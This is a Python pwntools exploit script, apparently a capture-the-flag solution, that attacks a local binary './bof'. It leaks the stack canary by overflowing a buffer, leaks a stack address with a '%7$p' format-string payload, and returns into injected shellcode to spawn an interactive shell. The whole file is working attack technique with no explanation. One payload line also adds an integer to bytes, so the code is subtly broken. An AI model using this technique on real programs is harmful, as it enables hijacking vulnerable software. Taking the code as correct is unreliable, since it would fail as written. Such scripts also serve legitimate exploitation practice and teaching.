from pwn import *

context(os='linux', arch='amd64')
e = ELF('./bof')

p = process('./bof')

buffer_offset = 0x110
padding_after_canary = 8
first = b'A'*0x119
p.sendlineafter(b'name?', first)
canary = u64(b'\x00'+p.recvn(7))
canary = p64(canary)
buffer_to_canary = buffer_offset - 8


fmt_payload = b"%7$p"
p.sendlineafter(b'Send your comment : ', fmt_payload)
p.recvuntil(b'Send your comment : ')
leaked_rbp_str = p.recvline().strip().decode()
log.info("Leaked rbp: " + leaked_rbp_str)
leaked_rbp = int(leaked_rbp_str, 16)

buffer_addr = leaked_rbp - 0x110
ret_address = p64(buffer_addr)


sh = asm(shellcraft.sh())

print(canary)

payload = sh.ljust(buffer_to_canary, b"A") + canary + padding_after_canary + ret_address

p.sendlineafter(": ", payload)
p.interactive()
